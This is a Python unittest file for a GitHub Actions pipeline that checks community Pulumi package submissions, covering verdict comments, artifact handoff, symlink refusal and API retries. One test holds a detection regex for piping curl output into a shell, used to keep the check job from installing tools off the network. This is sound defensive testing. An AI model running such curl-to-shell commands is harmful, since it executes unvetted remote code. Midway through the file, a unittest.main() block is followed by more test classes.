    def test_the_checks_own_comment_is_the_fact_sheet(self) -> None:
        self.assertEqual((self._found([self._comment("github-actions[bot]")]) or {})["id"], 1)

    def test_a_marker_in_someone_elses_comment_is_not_the_fact_sheet(self) -> None:
        for login in ("contributor", "some-other[bot]", None):
            self.assertIsNone(self._found([self._comment(login)]), login)

    def test_an_earlier_lookalike_does_not_hide_the_real_sheet(self) -> None:
        found = self._found([self._comment("contributor", 1), self._comment("github-actions[bot]", 2)])
        self.assertEqual((found or {})["id"], 2)

    def test_a_lookalike_does_not_mark_a_head_as_checked(self) -> None:
        with patch.object(github_api, "issue_comments", lambda pr: [self._comment("contributor")]):
            self.assertFalse(github_api.fact_sheet_reports(7, "a" * 40))


class ReportHandoffTests(unittest.TestCase):
    def _report(self, handoff: Path) -> list[str]:
        written: list[str] = []
        os.environ.update(PR="7", GITHUB_RUN_ID="42", GITHUB_REPOSITORY="x/y", HEAD_SHA="d" * 40)

        def post(pr: int, body: str) -> dict[str, Any]:
            written.append(body)
            return {}

        with patch.object(github_api, "fact_sheet_comment", lambda pr: None), \
             patch.object(github_api, "post_comment", post):
            comment_commands.report(handoff)
        return written

    def test_the_report_reads_the_directory_it_is_given(self) -> None:
        with tempfile.TemporaryDirectory() as scratch:
            Path(scratch, "000.factsheet.md").write_text("## ✅ ready")
            Path(scratch, comment_commands.VERDICT_FILE).write_text("pass")
            sheet, notice = self._report(Path(scratch))
        self.assertIn("## ✅ ready", sheet)
        self.assertIn("The check passed", notice)

    def test_an_empty_handoff_reports_an_unfinished_check(self) -> None:
        with tempfile.TemporaryDirectory() as scratch:
            sheet, notice = self._report(Path(scratch, "never-downloaded"))
        self.assertIn("did not finish", sheet)
        self.assertIn("reported no verdict", notice)

    def test_a_link_in_the_handoff_is_not_followed(self) -> None:
        with tempfile.TemporaryDirectory() as scratch:
            secret = Path(scratch, "elsewhere.txt")
            secret.write_text("not a fact-sheet")
            handoff = Path(scratch, "handoff")
            handoff.mkdir()
            (handoff / "000.factsheet.md").symlink_to(secret)
            (handoff / comment_commands.VERDICT_FILE).symlink_to(secret)
            sheet, notice = self._report(handoff)
        self.assertNotIn("not a fact-sheet", sheet)
        self.assertIn("reported no verdict", notice)


class HandoffWorkflowTests(unittest.TestCase):
    def _jobs(self) -> dict[str, Any]:
        workflow = Path(__file__).resolve().parents[3] / ".github/workflows/community-package-check.yml"
        return dict(yaml.safe_load(workflow.read_text())["jobs"])

    def test_the_report_takes_the_artifact_outside_its_checkout(self) -> None:
        steps = _steps(self._jobs()["report"])
        downloads = [s for s in steps if "actions/download-artifact" in s.get("uses", "")]
        self.assertEqual(len(downloads), 1)
        self.assertEqual(downloads[0]["with"]["path"], "${{ runner.temp }}/handoff")
        commands = [s["run"] for s in steps if "cli.py report" in s.get("run", "")]
        self.assertEqual(len(commands), 1)
        self.assertIn('--from "$RUNNER_TEMP/handoff"', commands[0])

    def test_no_checkout_in_a_check_workflow_keeps_its_credential(self) -> None:
        check_workflows = [w for w in _community_workflows()
                           if w.name.startswith(("community-package-check", "community-package-sweep"))]
        self.assertEqual(len(check_workflows), 3)
        for workflow in check_workflows:
            for name, job in yaml.safe_load(workflow.read_text())["jobs"].items():
                for step in _steps(job):
                    if "actions/checkout" in step.get("uses", ""):
                        self.assertIs((step.get("with") or {}).get("persist-credentials"), False,
                                      f"{workflow.name}: job '{name}'")

    def test_the_check_job_installs_no_cli_from_the_network(self) -> None:
        for step in _steps(self._jobs()["check"]):
            self.assertNotRegex(step.get("run", ""), r"curl[^\n]*\|\s*(ba)?sh|pulumi plugin install")


if __name__ == "__main__":
    unittest.main()


class ProviderNameFlagTests(unittest.TestCase):

    def _args(self) -> list[str]:
        seen: list[list[str]] = []

        class Done:
            returncode = 0
            stdout = ""
            stderr = ""

        def fake(args: list[str], **kwargs: Any) -> Done:
            seen.append(args)
            return Done()

        with patch.object(subprocess, "run", fake):
            resourcedocsgen.generate_metadata("incsteps/pulumi-provider-multipass", "schema.json",
                                              "v0.1.0", "multipass")
        return seen[0]

    def test_the_schema_name_is_passed_not_the_repo_name(self) -> None:
        args = self._args()
        self.assertIn("--providerName", args)
        self.assertEqual(args[args.index("--providerName") + 1], "multipass")

    def test_a_repo_named_for_neither_still_generates(self) -> None:
        self.assertNotIn("provider-multipass", self._args())


class GenerationErrorTests(unittest.TestCase):
    def test_the_first_line_survives_truncation(self) -> None:
        message = "Error: --providerName doesn't match the schema name\n" + "stack\n" * 500

        class Failed:
            returncode = 1
            stdout = ""
            stderr = message

        with patch.object(subprocess, "run", lambda *a, **k: Failed()):
            generated, output = resourcedocsgen.generate_metadata("o/r", "schema.json", "v1", "r")
        self.assertFalse(generated)
        self.assertIn("--providerName doesn't match the schema name", output)


class DroppedFrontMatterTests(unittest.TestCase):
    def test_dropped_keys_are_shown_when_generation_succeeds(self) -> None:
        class Done:
            returncode = 0
            stdout = ""
            stderr = ("2026/12/16 17:00:00 WARN Dropping front matter key from fetched docs page "
                      "source=https://example.com/_index.md key=weight reason=\"not an allowed key\"\n"
                      "2026/12/16 17:00:00 INFO unrelated\n")

        err = io.StringIO()
        with patch.object(subprocess, "run", lambda *a, **k: Done()), contextlib.redirect_stderr(err):
            generated, _ = resourcedocsgen.generate_metadata("o/r", "schema.json", "v1", "r")
        self.assertTrue(generated)
        lines = err.getvalue().splitlines()
        self.assertEqual(lines[0], "::group::resourcedocsgen dropped front matter keys from o/r@v1")
        self.assertEqual(len(lines), 3)
        self.assertIn("key=weight", lines[1])
        self.assertTrue(lines[1].startswith("| "))
        self.assertEqual(lines[2], "::endgroup::")

    def test_nothing_is_shown_when_no_key_was_dropped(self) -> None:
        class Done:
            returncode = 0
            stdout = ""
            stderr = "2026/12/16 17:00:00 INFO unrelated\n"

        err = io.StringIO()
        with patch.object(subprocess, "run", lambda *a, **k: Done()), contextlib.redirect_stderr(err):
            resourcedocsgen.generate_metadata("o/r", "schema.json", "v1", "r")
        self.assertEqual(err.getvalue(), "")


class SchemaVersionTests(unittest.TestCase):
    def test_a_v_prefixed_schema_version_matches_a_v_prefixed_tag(self) -> None:
        self.assertTrue(verify_entry._schema_version_matches("v0.1.0", "v0.1.0"))

    def test_a_bare_schema_version_still_matches(self) -> None:
        self.assertTrue(verify_entry._schema_version_matches("0.1.0", "v0.1.0"))

    def test_a_different_version_still_fails(self) -> None:
        self.assertFalse(verify_entry._schema_version_matches("v0.2.0", "v0.1.0"))


class FetchPrTests(unittest.TestCase):
    def test_every_allowlisted_file_arrives_at_the_pr_head(self) -> None:
        contents = {str(package_list.PATH): '{"include":[]}',
                    str(package_list.PUBLISHER_NAMES_PATH): '{"Incremental Steps": "incsteps"}'}
        with tempfile.TemporaryDirectory() as scratch:
            root = Path(scratch)
            for path in package_list.ALLOWED_PATHS:
                (root / path).parent.mkdir(parents=True, exist_ok=True)
            cwd = os.getcwd()
            os.chdir(root)
            try:
                with patch.object(github_api, "pull_request",
                                  lambda pr: {"head": {"sha": "c" * 40}}), \
                     patch.object(github_api, "repo", lambda: "x/y"), \
                     patch.object(github_api, "file_content_at",
                                  lambda slug, path, ref: contents[path]), \
                     patch.object(github_api, "pull_request_files",
                                  lambda pr: [str(p) for p in package_list.ALLOWED_PATHS]):
                    cli.run_fetch_pr(argparse.Namespace(pr=7, changed_files="changed.txt", out="."))
                for name, body in contents.items():
                    self.assertEqual(Path(name).read_text(), body)
            finally:
                os.chdir(cwd)


class CheckCrashTests(unittest.TestCase):
    def test_a_broken_check_is_not_a_verdict(self) -> None:
        with tempfile.TemporaryDirectory() as scratch:
            args = argparse.Namespace(diff="origin/master", changed_files=None, out=scratch)
            with patch.object(cli, "_check", side_effect=RuntimeError("the network went away")):
                self.assertEqual(cli.run_check(args), 2)
            sheet = (Path(scratch) / "000.factsheet.md").read_text()
        self.assertIn("could not run", sheet)
        self.assertIn("the network went away", sheet)


def _run_report(sheets: dict[str, str], existing: dict[str, Any] | None = None,
                posted: dict[str, Any] | None = None) -> list[str]:
    written: list[str] = []

    def post(pr: int, body: str) -> dict[str, Any]:
        written.append(body)
        return posted or {}
    with tempfile.TemporaryDirectory() as scratch:
        root = Path(scratch)
        for name, body in sheets.items():
            (root / name).write_text(body)
        cwd = os.getcwd()
        os.chdir(root)
        try:
            os.environ.update(PR="7", GITHUB_RUN_ID="42", GITHUB_REPOSITORY="x/y",
                              HEAD_SHA="d" * 40)
            with patch.object(github_api, "fact_sheet_comment", lambda pr: existing), \
                 patch.object(github_api, "post_comment", post), \
                 patch.object(github_api, "edit_comment", lambda cid, body: written.append(body)):
                comment_commands.report()
        finally:
            os.chdir(cwd)
    return written


def _notice_for(verdict: str | None, sheet_url: str = "https://c/1") -> str:
    sheets = {"000.factsheet.md": "## ✅ ready"}
    if verdict is not None:
        sheets[comment_commands.VERDICT_FILE] = verdict
    return _run_report(sheets, existing={"id": 1, "html_url": sheet_url})[-1]


class ReportTests(unittest.TestCase):
    def test_a_written_sheet_is_posted(self) -> None:
        self.assertIn("## ✅ ready", _run_report({"000.factsheet.md": "## ✅ ready"})[0])

    def test_no_sheet_replaces_the_comment_with_a_failure_notice(self) -> None:
        written = _run_report({}, existing={"id": 1, "body": "old fact-sheet"})
        self.assertIn("did not finish", written[0])
        self.assertIn("/actions/runs/42", written[0])


class VerdictNoticeTests(unittest.TestCase):
    _notice = staticmethod(_notice_for)

    def test_the_verdict_is_a_new_comment_beside_the_edited_sheet(self) -> None:
        written = _run_report(
            {"000.factsheet.md": "## ✅ ready", comment_commands.VERDICT_FILE: "pass"},
            existing={"id": 1, "html_url": "https://c/1"})
        self.assertEqual(len(written), 2)
        self.assertIn("https://c/1", written[1])

    def test_a_pass_says_nothing_more_is_required(self) -> None:
        self.assertIn("nothing more is required", self._notice("pass"))

    def test_a_warning_names_the_advisory_checks(self) -> None:
        self.assertIn("advisory", self._notice("warn"))

    def test_a_failure_asks_for_a_re_run(self) -> None:
        notice = self._notice("fail")
        self.assertIn("did not pass", notice)
        self.assertIn("/check", notice)

    def test_every_notice_links_the_fact_sheet(self) -> None:
        for verdict in ("pass", "warn", "fail", "nothing"):
            self.assertIn("https://c/1", self._notice(verdict))

    def test_every_notice_names_the_head_it_checked(self) -> None:
        for verdict in ("pass", "warn", "fail", "nothing", None):
            self.assertIn("d" * 12, self._notice(verdict))

    def test_a_missing_verdict_blames_the_check_not_the_package(self) -> None:
        notice = self._notice(None)
        self.assertIn("did not finish", notice)
        self.assertIn("/actions/runs/42", notice)

    def test_a_crash_is_told_apart_from_a_lost_artifact(self) -> None:
        self.assertIn("crashed", self._notice("broken"))
        self.assertNotIn("crashed", self._notice(None))

    def test_no_fact_sheet_url_leaves_no_link_to_nowhere(self) -> None:
        for verdict in ("pass", "warn", "fail", "nothing", "broken", None):
            notice = self._notice(verdict, sheet_url="")
            self.assertNotIn("]()", notice)
            self.assertNotIn("fact-sheet", notice)

    def test_a_new_sticky_takes_its_url_from_the_post_response(self) -> None:
        written = _run_report(
            {"000.factsheet.md": "## ✅ ready", comment_commands.VERDICT_FILE: "pass"},
            posted={"id": 9, "html_url": "https://c/9"})
        self.assertIn("https://c/9", written[-1])


class CheckedHeadTests(unittest.TestCase):
    def _sheet(self) -> dict[str, Any]:
        return {"id": 1, "body": _run_report({"000.factsheet.md": "## ✅ ready"})[0]}

    def test_the_sweep_reads_the_head_the_report_recorded(self) -> None:
        sheet = self._sheet()
        with patch.object(github_api, "fact_sheet_comment", lambda pr: sheet):
            self.assertTrue(github_api.fact_sheet_reports(7, "d" * 40))

    def test_another_head_is_not_taken_as_checked(self) -> None:
        sheet = self._sheet()
        with patch.object(github_api, "fact_sheet_comment", lambda pr: sheet):
            self.assertFalse(github_api.fact_sheet_reports(7, "e" * 40))

    def test_a_pr_without_a_fact_sheet_has_nothing_checked(self) -> None:
        with patch.object(github_api, "fact_sheet_comment", lambda pr: None):
            self.assertFalse(github_api.fact_sheet_reports(7, "d" * 40))

    def test_the_sheet_is_still_found_by_its_own_marker(self) -> None:
        self.assertIn(github_api.FACT_SHEET_MARKER, self._sheet()["body"])


class VerdictFileTests(unittest.TestCase):
    def _verdict(self, manifests: list[Manifest]) -> str:
        entries = [Entry("x/pulumi-demo", "s.json")] * len(manifests)
        pending = list(manifests)
        with tempfile.TemporaryDirectory() as scratch:
            changed = Path(scratch, "changed.txt")
            changed.write_text(str(package_list.PATH))
            with patch.object(package_list, "at_ref", lambda ref: "{}"), \
                 patch.object(package_list, "current", lambda: "{}"), \
                 patch.object(package_list, "added_entries", lambda base, head: entries), \
                 patch.object(resourcedocsgen, "ensure_built", lambda: None), \
                 patch.object(cli, "_publisher_owners_at", lambda ref: {}), \
                 patch.object(cli, "_merge_base", lambda ref: "base"), \
                 patch.object(verify_entry, "verify", lambda e, owners: pending.pop(0)):
                self.exit_code = cli._check(argparse.Namespace(diff="origin/master", out=scratch,
                                                               changed_files=str(changed)))
            return Path(scratch, comment_commands.VERDICT_FILE).read_text()

    def test_a_green_package_writes_pass(self) -> None:
        self.assertEqual(self._verdict([_manifest(green=True)]), "pass")

    def test_a_green_package_with_advisories_writes_warn(self) -> None:
        self.assertEqual(self._verdict([_manifest(green=True, warnings=True)]), "warn")

    def test_a_red_package_writes_fail(self) -> None:
        self.assertEqual(self._verdict([_manifest(green=False)]), "fail")

    def test_a_red_package_does_not_fail_the_run(self) -> None:
        self._verdict([_manifest(green=False)])
        self.assertEqual(self.exit_code, 0)

    def test_one_red_package_outweighs_a_green_one(self) -> None:
        self.assertEqual(self._verdict([_manifest(green=True), _manifest(green=False)]), "fail")

    def test_a_crash_records_a_verdict_of_its_own(self) -> None:
        with tempfile.TemporaryDirectory() as scratch:
            args = argparse.Namespace(diff="origin/master", changed_files=None, out=scratch)
            with patch.object(cli, "_check", side_effect=RuntimeError("the network went away")):
                cli.run_check(args)
            self.assertEqual(Path(scratch, comment_commands.VERDICT_FILE).read_text(), "broken")

    def test_a_red_package_outranks_a_warning(self) -> None:
        self.assertEqual(cli.verdict_for([_manifest(green=False, warnings=True)]), "fail")


class CommentPaginationTests(unittest.TestCase):
    def _paged(self, total: int) -> list[dict[str, Any]]:
        pages = [[{"id": n, "body": "..."} for n in range(start, min(start + 100, total))]
                 for start in range(0, max(total, 1), 100)]
        marker = github_api.FACT_SHEET_MARKER
        if total:
            pages[-1][-1]["body"] = marker + " newest"

        def request(path: str, method: str = "GET", body: Any = None) -> Any:
            page = int(path.split("&page=")[1])
            return pages[page - 1] if page <= len(pages) else []

        with patch.object(github_api, "request", request), \
             patch.object(github_api, "repo", lambda: "x/y"):
            return github_api.issue_comments(7)

    def test_every_page_is_read(self) -> None:
        self.assertEqual(len(self._paged(250)), 250)

    def test_a_marker_past_the_first_page_is_still_found(self) -> None:
        marker = github_api.FACT_SHEET_MARKER
        found = [c for c in self._paged(250) if marker in c["body"]]
        self.assertEqual([c["id"] for c in found], [249])


class TransientFailureTests(unittest.TestCase):
    def _http_error(self, code: int) -> urllib.error.HTTPError:
        return urllib.error.HTTPError("https://api.github.com/x", code, "boom",
                                      email.message.Message(), None)

    def _call(self, outcomes: list[Any], method: str = "GET") -> Any:
        attempts = iter(outcomes)

        def urlopen(req: Any, timeout: int = 0) -> Any:
            outcome = next(attempts)
            if isinstance(outcome, Exception):
                raise outcome
            return contextlib.closing(io.BytesIO(outcome))

        with patch.object(urllib.request, "urlopen", urlopen), \
             patch.object(time, "sleep", lambda seconds: None):
            return github_api.request("/x", method, {"body": "hi"} if method == "POST" else None)

    def test_a_gateway_timeout_is_retried_until_it_succeeds(self) -> None:
        self.assertEqual(self._call([self._http_error(504), b'{"ok": true}']), {"ok": True})

    def test_a_dropped_connection_is_retried(self) -> None:
        self.assertEqual(self._call([ConnectionResetError("reset"), b'{"ok": true}']), {"ok": True})

    def test_a_body_cut_off_mid_read_is_retried(self) -> None:
        self.assertEqual(self._call([http.client.IncompleteRead(b"{"), b'{"ok": true}']), {"ok": True})

    def test_a_transient_failure_that_never_clears_is_raised(self) -> None:
        with self.assertRaises(urllib.error.HTTPError):
            self._call([self._http_error(503)] * github_api.ATTEMPTS)

    def test_a_rejection_is_not_retried(self) -> None:
        with self.assertRaises(urllib.error.HTTPError):
            self._call([self._http_error(422), b"{}"])

    def test_a_write_is_never_retried(self) -> None:
        with self.assertRaises(urllib.error.HTTPError):
            self._call([self._http_error(504), b"{}"], "POST")

    def test_a_missing_raw_file_reads_as_missing(self) -> None:
        with patch.object(github_api, "_read", side_effect=self._http_error(404)):
            self.assertIsNone(github_api.raw_file("o/r", "sha", "schema.json"))

    def test_an_unfetchable_raw_file_is_not_reported_as_missing(self) -> None:
        with patch.object(github_api, "_read", side_effect=self._http_error(500)):
            with self.assertRaises(urllib.error.HTTPError):
                github_api.raw_file("o/r", "sha", "schema.json")
